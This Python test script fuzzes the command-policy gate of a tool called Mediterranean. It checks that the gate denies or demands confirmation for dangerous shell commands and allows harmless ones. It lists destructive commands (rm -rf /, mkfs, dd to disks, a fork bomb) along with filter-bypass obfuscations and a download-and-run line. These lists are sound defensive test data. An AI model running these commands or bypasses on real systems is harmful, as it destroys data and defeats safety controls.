#!/usr/bin/env python3
"""Brute-force policy-gate test for Mediterranean.

Generates a large corpus of dangerous, wrapped, obfuscated, confirm-only and
benign commands and asserts the expected policy decision through the real CLI
(`policy check`).  Optionally (--exec-host) verifies the gate end-to-end on a
real host using only commands that are safe even if the gate failed (denied
commands touching non-existent users/devices, and confirmation-gated marker
file deletion that must not execute non-interactively).

Usage:
  python3 test/policy_bruteforce.py --binary target/release/mediterranean.exe
  python3 test/policy_bruteforce.py --binary ... --exec-host wsl-ubuntu
"""
import argparse
import itertools
import json
import os
import random
import shutil
import subprocess
import sys
import tempfile
import time
from concurrent.futures import ThreadPoolExecutor

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
DEFAULT_BIN = os.path.join(ROOT, "target", "release", "mediterranean.exe")


def make_binary(args):
    bin_path = args.binary or os.environ.get("MEDITERRANEAN_BIN") or DEFAULT_BIN
    if not os.path.exists(bin_path):
        raise SystemExit(f"binary not found: {bin_path}")
    return bin_path


def check_policy(binary, data_dir, cmd, timeout=30):
    proc = subprocess.run(
        [binary, "--data-dir", data_dir, "--json", "policy", "check", f"--cmd={cmd}"],
        capture_output=True,
        timeout=timeout,
    )
    out = proc.stdout.decode("utf-8", "replace")
    err = proc.stderr.decode("utf-8", "replace")
    if proc.returncode != 0:
        raise RuntimeError(f"rc={proc.returncode} cmd={cmd!r} stderr={err[:400]} stdout={out[:400]}")
    try:
        body = json.loads(out)
    except Exception as exc:
        raise RuntimeError(f"invalid JSON for {cmd!r}: {exc}; stdout={out[:400]}")
    if not body.get("ok"):
        raise RuntimeError(f"not ok for {cmd!r}: {body}")
    return body["data"]["decision"]


def run_policy_checks(binary, data_dir, items, workers):
    """items: list of (cmd, expectation) where expectation in allow/deny/block."""
    failures = []
    stats = {"allow": 0, "deny": 0, "require_confirm": 0}
    rules = {}

    def one(item):
        cmd, expectation = item
        try:
            decision = check_policy(binary, data_dir, cmd)
        except Exception as exc:
            return (cmd, expectation, None, str(exc))
        return (cmd, expectation, decision, None)

    with ThreadPoolExecutor(max_workers=workers) as pool:
        for cmd, expectation, decision, error in pool.map(one, items):
            if error:
                failures.append((expectation, cmd, f"ERROR: {error}"))
                continue
            kind = decision.get("decision")
            stats[kind] = stats.get(kind, 0) + 1
            if kind in ("deny", "require_confirm"):
                rid = decision.get("rule_id", "?")
                rules[rid] = rules.get(rid, 0) + 1
            if expectation == "allow" and kind != "allow":
                failures.append((expectation, cmd, f"expected allow, got {decision}"))
            elif expectation == "deny" and kind != "deny":
                failures.append((expectation, cmd, f"expected deny, got {decision}"))
            elif expectation == "block" and kind == "allow":
                failures.append((expectation, cmd, f"expected block, got {decision}"))
    return failures, stats, rules


DENY_BASES = [
    "rm -rf /",
    "rm -rf /*",
    "mkfs.ext4 /dev/sda1",
    "dd if=/dev/zero of=/dev/sda",
    "echo x > /dev/sda",
    "reboot",
    "shutdown -h now",
    "halt",
    "poweroff",
    "init 0",
    "telinit 6",
    "chmod -R 777 /",
    "chmod --recursive 0777 /",
    "wipefs -a /dev/sda",
    "shred -u /dev/sda",
    "userdel ubuntu",
    "deluser ubuntu",
    ":(){ :|:& };:",
    # web-sourced shell filter bypasses (empty vars, substitutions, brace expansion, attached redirects)
    "r$@m -rf /",
    "r$*m -rf /",
    "r${u}m -rf /",
    "r``m -rf /",
    "r$(u)m -rf /",
    "r`true`m -rf /",
    "rebo$@ot",
    "us$@erdel ubuntu",
    "{rm,-rf,/}",
    "{reboot,}",
    "{userdel,ubuntu}",
    "{mkfs.ext4,/dev/sda1}",
    "{chmod,-R,777,/}",
    "{shutdown,-h,now}",
    "{dd,if=/dev/zero,of=/dev/sda}",
    "rm</dev/null -rf /",
]

DENY_FIRST_TOKEN_PATHS = {
    "rm": "/bin/rm",
    "mkfs.ext4": "/sbin/mkfs.ext4",
    "dd": "/bin/dd",
    "echo": "/bin/echo",
    "reboot": "/sbin/reboot",
    "shutdown": "/sbin/shutdown",
    "halt": "/sbin/halt",
    "poweroff": "/sbin/poweroff",
    "init": "/sbin/init",
    "telinit": "/sbin/telinit",
    "chmod": "/bin/chmod",
    "wipefs": "/sbin/wipefs",
    "shred": "/bin/shred",
    "userdel": "/usr/sbin/userdel",
    "deluser": "/usr/sbin/deluser",
}

WRAPPERS = [
    "{}",
    "sudo {}",
    "sudo -u root {}",
    "sudo -uroot {}",
    "sudo -n {}",
    "env {}",
    "env FOO=bar {}",
    "env -i PATH=/bin {}",
    'env -S "{}"',
    "nohup {}",
    "timeout 5 {}",
    "timeout -s KILL 5 {}",
    "nice -n 5 {}",
    "nice -n5 {}",
    "ionice -c 3 {}",
    "xargs {}",
    "xargs -0 {}",
    "command {}",
    "exec {}",
    "exec -a job {}",
    'bash -c "{}"',
    'bash -lc "{}"',
    'bash -O extglob -c "{}"',
    "sh -c '{}'",
    'dash -c "{}"',
    'zsh -c "{}"',
    'eval "{}"',
    'su -c "{}"',
    "busybox {}",
    "unshare -r {}",
    "nsenter -t 1 -m {}",
    "taskset -c 0 {}",
    'sudo bash -c "{}"',
    'env -i PATH=/bin bash -c "{}"',
    "$( {})",
    "`{}`",
    "true && {}",
    "false || {}",
    "ls; {}",
    "echo ok | {}",
    "if true; then {}; fi",
    "( {} )",
    '/bin/sh -c "{}"',
    '/usr/bin/env /bin/sh -c "{}"',
]

CHAIN_TEMPLATES = [
    "true && {}",
    "false || {}",
    "ls; {}",
    "echo ok | {}",
    "( {} )",
    "$( {})",
    "`{}`",
    "if true; then {}; fi",
    "for i in 1; do {}; done",
    "echo hi\n{}",
]

CONFIRM_BASES = [
    "rm -f /tmp/a.log",
    "kill -9 1",
    "pkill nginx",
    "systemctl restart nginx",
    "systemctl --no-block stop nginx",
    "chmod 600 /tmp/a",
    "sed -i 's/a/b/' /tmp/x",
    "docker rm -f web",
    "kubectl -n prod delete pod x",
    "apt-get -y remove nginx",
    "find /tmp -name x -delete",
    "find / -exec /bin/rm -rf {} +",
    "python3 -c 'print(1)'",
    "perl -e 'print 1'",
    "node -e 'console.log(1)'",
    "awk 'BEGIN{system(\"echo hi\")}'",
    "bash < /tmp/script.sh",
    'bash -c "$CMD"',
    "echo 'print(1)' | python3",
    "curl -o /tmp/x.sh http://x && bash /tmp/x.sh",
    "a=1; $CMD -f /tmp/x",
    "find /tmp -name x -ok rm {} \\;",
    # web-sourced bypass primitives that must at least require confirmation
    "echo id | $0",
    "$(echo rm) -rf /",
    "`echo rm` -rf /",
    "${PATH:0:1}bin${PATH:0:1}rm -rf /",
    'ls "${PATH:0:1}etc${PATH:0:1}passwd"',
    "ls ${LS_COLORS:10:1}reboot",
    "rev<<<'imaohw' | sh",
    "echo cmVib290 | base64 -d | bash",
    "sed 's/x/reboot/e' /tmp/a",
    "sed '1e reboot' /tmp/a",
    "find /tmp -name x -exec reboot \\;",
    "find /tmp -name x -execdir reboot +",
    "tar -cf /tmp/x.tar /tmp --checkpoint-action=exec='reboot'",
    "/???/??t /etc/passwd",
    "./scr* x",
    "source /tmp/x.sh",
    ". /tmp/x.sh",
    "X=$'uname\\x20-a'&&$X",
    "chmod</dev/null 777 /tmp/a",
]

BENIGN = [
    "ls -la /var/log",
    "tail -f app.log",
    "tail -n 200 /var/log/syslog",
    "grep -rn \"rm -rf /\" /var/log",
    "grep -rn \"bash -c\" /var/log",
    "grep -c \"ERROR\" /var/log/app.log",
    "echo \"rm -rf /\"",
    "echo \"reboot\"",
    "echo reboot",
    "printf '%s\\n' 'rm -rf /'",
    "find /var/log -name \"*.log\" -mtime +7",
    "find / -name \"*.conf\" 2>/dev/null",
    "find /tmp -mindepth 1 -maxdepth 1 -printf '%y\\t%s\\n'",
    "LC_ALL=C find '/tmp' -mindepth 1 -maxdepth 1 -printf '%y\\t%s\\t%T@\\t%f\\n'",
    "ps -ef | grep java",
    "ps -eo pid,comm,args --no-headers 2>/dev/null | awk '$2 == \"java\" { pid=$1; $1=\"\"; $2=\"\"; sub(/^  */, \"\"); print pid \"\\t\" $0 }' | head -n 30",
    "java -version 2>&1 | head -n 3",
    "java -jar /opt/app.jar",
    "systemctl status nginx",
    "systemctl status nginx --no-pager",
    "systemctl --no-pager status nginx",
    "systemctl is-active nginx",
    "service nginx status",
    "docker ps",
    "docker ps --format \"{{.Names}}\"",
    "kubectl get pods -n prod",
    "apt list --installed",
    "python3 script.py",
    "python3 --version",
    "python3 -m json.tool /tmp/a.json",
    "node -v",
    "bash script.sh",
    "bash /opt/scripts/health.sh",
    "bash -c 'echo hello'",
    "bash -O extglob -c 'echo hi'",
    "curl -s http://127.0.0.1:8080/health",
    "curl -s http://x/data.json -o /tmp/a.json",
    "wget -O /tmp/x http://example.com/file",
    "sed -n '1,20p' /etc/hosts",
    "awk '{print $1}' /var/log/x",
    "journalctl -u nginx --since \"1 hour ago\" --no-pager",
    "cat /etc/os-release",
    "uname -a",
    "uptime",
    "hostname",
    "id",
    "free -m",
    "df -h",
    "du -sh /var/log",
    "lsblk",
    "ss -lntp",
    "netstat -tulnp",
    "top -bn1",
    "wc -l /var/log/syslog",
    "date",
    "whoami",
    "git status",
    "tar -czf /tmp/logs.tar.gz /var/log",
    "echo $$",
    "echo {a,b}",
    "cp file{,.bak} /tmp/",
    "echo ${HOME}",
    "echo $HOME",
    "grep -rn \"a>b\" /var/log",
    "ps -eo pid,comm 2>/dev/null | awk '{print $1}'",
]

TRANSFORM_CHARS = "abcxyz ;|&()\"'\\$`\n\t=<>/.-{}[]0123456789"


def first_token(cmd):
    return cmd.split(" ", 1)[0]


def rest_after_first(cmd):
    parts = cmd.split(" ", 1)
    return parts[1] if len(parts) > 1 else ""


def with_first(cmd, token):
    rest = rest_after_first(cmd)
    return token + (" " + rest if rest else "")


def transform_variants(base):
    """Deterministic dangerous-command obfuscations that must all still be denied."""
    variants = []
    tokens = base.split(" ")
    has_backtick = "`" in base
    # single/double quote every token (only for bases without quotes)
    if "'" not in base and '"' not in base and not has_backtick:
        variants.append(" ".join("'" + t + "'" for t in tokens))
        variants.append(" ".join('"' + t + '"' for t in tokens))
    tok0 = first_token(base)
    if len(tok0) >= 2 and not has_backtick:
        variants.append(with_first(base, tok0[0] + "''" + tok0[1:]))
        variants.append(with_first(base, "".join("\\" + c for c in tok0)))
        variants.append(
            with_first(base, "$'" + "".join("\\x%02x" % ord(c) for c in tok0) + "'")
        )
    variants.append(base.replace(" ", "${IFS}"))
    variants.append(base.replace(" ", "$IFS"))
    variants.append(base.replace(" ", "   "))
    variants.append(base.replace(" ", "\t"))
    if tok0 in DENY_FIRST_TOKEN_PATHS:
        variants.append(with_first(base, DENY_FIRST_TOKEN_PATHS[tok0]))
    for tmpl in CHAIN_TEMPLATES:
        if "`" in tmpl and has_backtick:
            continue
        variants.append(tmpl.replace("{}", base))
    return variants


def random_garbage(rng, n):
    out = []
    for _ in range(n):
        length = rng.randint(1, 120)
        out.append("".join(rng.choice(TRANSFORM_CHARS) for _ in range(length)))
    return out


def run_exec_checks(binary, host):
    """End-to-end checks on a real configured host; all commands are safe if the gate fails."""
    failures = []

    def run(args):
        p = subprocess.run([binary, "--json"] + args, capture_output=True, timeout=60)
        out = p.stdout.decode("utf-8", "replace")
        try:
            body = json.loads(out)
        except Exception:
            body = None
        return p.returncode, body, out

    rc, body, out = run(["host", "test", host])
    if not (rc == 0 and body and body.get("ok") and body["data"].get("trusted")):
        failures.append(f"host test failed: rc={rc} out={out[:300]}")
        return failures

    # Policy-denied commands (safe even if the gate failed: nonexistent user/device).
    denied_exec = [
        "userdel med_brute_no_such_user",
        "'userdel' med_brute_no_such_user",
        "/usr/sbin/userdel med_brute_no_such_user",
        "sudo -n /usr/sbin/userdel med_brute_no_such_user",
        "env FOO=1 /usr/sbin/userdel med_brute_no_such_user",
        'bash -c "userdel med_brute_no_such_user"',
        "$'\\x75serdel' med_brute_no_such_user",
        "mkfs.ext4 /dev/med_brute_no_such_dev",
        "dd if=/dev/zero of=/dev/med_brute_no_such_dev bs=1M count=1",
        "busybox userdel med_brute_no_such_user",
        "{userdel,med_brute_no_such_user}",
        "userdel</dev/null med_brute_no_such_user",
        'env -S "userdel med_brute_no_such_user"',
    ]
    for cmd in denied_exec:
        rc, body, out = run(["exec", "--host", host, "--cmd", cmd])
        ok = (
            rc == 4
            and body
            and body.get("ok") is False
            and body.get("error", {}).get("code") == "policy_denied"
        )
        if not ok:
            failures.append(f"exec deny failed: {cmd!r} rc={rc} out={out[:300]}")

    rc, body, out = run(["exec", "--host", host, "--cmd", "touch /tmp/med_brute_marker && echo READY"])
    if not (rc == 0 and body and body.get("ok")):
        failures.append(f"marker setup failed: rc={rc} out={out[:300]}")
        return failures

    confirm_exec = [
        "rm -f /tmp/med_brute_marker",
        'bash -c "rm -f /tmp/med_brute_marker"',
        "/bin/rm -f /tmp/med_brute_marker",
        "find /tmp -name med_brute_marker -delete",
        "python3 -c \"print('hi')\"",
        "find /tmp -name med_brute_marker -exec rm -f {} \\;",
        "echo $(rm -f /tmp/med_brute_marker)",
    ]
    for cmd in confirm_exec:
        rc, body, out = run(["exec", "--host", host, "--cmd", cmd])
        ok = (
            rc == 3
            and body
            and body.get("ok") is False
            and body.get("error", {}).get("code") == "confirmation_required"
        )
        if not ok:
            failures.append(f"exec confirm gate failed: {cmd!r} rc={rc} out={out[:300]}")

    rc, body, out = run(
        ["exec", "--host", host, "--cmd", "test -f /tmp/med_brute_marker && echo MARKER_STILL_EXISTS"]
    )
    if not (rc == 0 and body and "MARKER_STILL_EXISTS" in body["data"]["stdout"]):
        failures.append(f"confirm-gated deletion actually executed! rc={rc} out={out[:300]}")

    rc, body, out = run(["exec", "--host", host, "--cmd", "unlink /tmp/med_brute_marker && echo CLEANED"])
    if not (rc == 0 and body and body.get("ok")):
        failures.append(f"cleanup failed: rc={rc} out={out[:300]}")

    rc, body, out = run(["exec", "--host", host, "--cmd", "echo ALIVE"])
    if not (rc == 0 and body and "ALIVE" in body["data"]["stdout"]):
        failures.append(f"host not alive after tests: rc={rc} out={out[:300]}")
    return failures


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--binary", default=None)
    parser.add_argument("--exec-host", default=None)
    parser.add_argument("--seed", type=int, default=20261217)
    parser.add_argument("--workers", type=int, default=8)
    args = parser.parse_args()
    binary = make_binary(args)
    rng = random.Random(args.seed)

    data_dir = tempfile.mkdtemp(prefix="med-policy-brute-")
    started = time.time()
    try:
        # Warm up once so concurrent processes don't race on first-run setup.
        check_policy(binary, data_dir, "ls")

        items = []
        # 1. Deny bases × single wrappers.
        for base in DENY_BASES:
            wrappers_for_base = [
                w for w in WRAPPERS if not ("`" in w and "`" in base)
            ]
            for wrapper in wrappers_for_base:
                items.append((wrapper.replace("{}", base), "deny"))
        # 2. Deny bases × deterministic obfuscations/chains.
        for base in DENY_BASES:
            for variant in transform_variants(base):
                items.append((variant, "deny"))
        # 3. Random double-wrapper combinations for deny bases.
        for _ in range(250):
            base = rng.choice(DENY_BASES)
            wrappers_for_base = [
                w for w in WRAPPERS if not ("`" in w and "`" in base)
            ]
            w1 = rng.choice(wrappers_for_base)
            w2 = rng.choice(wrappers_for_base)
            cmd = w2.replace("{}", w1.replace("{}", base))
            items.append((cmd, "deny"))
        # 4. Confirm bases × wrappers and random double wrappers.
        confirm_wrappers = [w for w in WRAPPERS if w not in ("{}",)][:22]
        for base, wrapper in itertools.product(CONFIRM_BASES, confirm_wrappers):
            items.append((wrapper.replace("{}", base), "block"))
        for _ in range(180):
            base = rng.choice(CONFIRM_BASES)
            w1 = rng.choice(confirm_wrappers)
            w2 = rng.choice(confirm_wrappers)
            cmd = w2.replace("{}", w1.replace("{}", base))
            items.append((cmd, "block"))
        # 5. Benign corpus must be allowed.
        for cmd in BENIGN:
            items.append((cmd, "allow"))
        # 6. Random garbage must never crash or break JSON output.
        for cmd in random_garbage(rng, 120):
            items.append((cmd, "any"))

        failures, stats, rules = run_policy_checks(binary, data_dir, items, args.workers)
    finally:
        shutil.rmtree(data_dir, ignore_errors=True)

    elapsed = time.time() - started
    print(f"policy checks: {len(items)} cases in {elapsed:.1f}s (workers={args.workers})")
    print(f"decisions: allow={stats.get('allow', 0)} deny={stats.get('deny', 0)} "
          f"require_confirm={stats.get('require_confirm', 0)}")
    print("matched rules:", ", ".join(f"{k}={v}" for k, v in sorted(rules.items())))

    if args.exec_host:
        exec_failures = run_exec_checks(binary, args.exec_host)
        print(f"exec integration on {args.exec_host}: "
              f"{'OK' if not exec_failures else repr(len(exec_failures)) + ' failures'}")
        failures.extend(("exec", f, "") for f in exec_failures)

    if failures:
        print(f"FAILURES: {len(failures)}")
        for expectation, cmd, detail in failures[:40]:
            print(f"  [{expectation}] {cmd!r} -> {detail}")
        return 1
    print("ALL POLICY BRUTE-FORCE TESTS PASSED")
    return 0


if __name__ == "__main__":
    sys.exit(main())
